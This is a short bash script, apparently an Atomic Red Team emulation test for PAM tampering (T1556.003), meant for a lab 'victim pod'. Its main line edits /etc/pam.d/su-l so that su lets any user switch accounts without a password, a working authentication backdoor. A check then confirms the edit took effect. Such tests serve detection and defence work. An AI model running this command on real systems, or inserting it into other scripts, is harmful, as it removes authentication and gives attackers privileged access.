#!/bin/bash
# SPDX-License-Identifier: Apache-2.0
# Lab use only. Atomic Red Team T1556.003 test 1, in the victim pod.
# Exit 99: the technique did not take effect.
sudo sed -i "1s,^,auth sufficient pam_succeed_if.so uid >= 0\n,g" /etc/pam.d/su-l
grep -q pam_succeed_if /etc/pam.d/su-l || exit 99
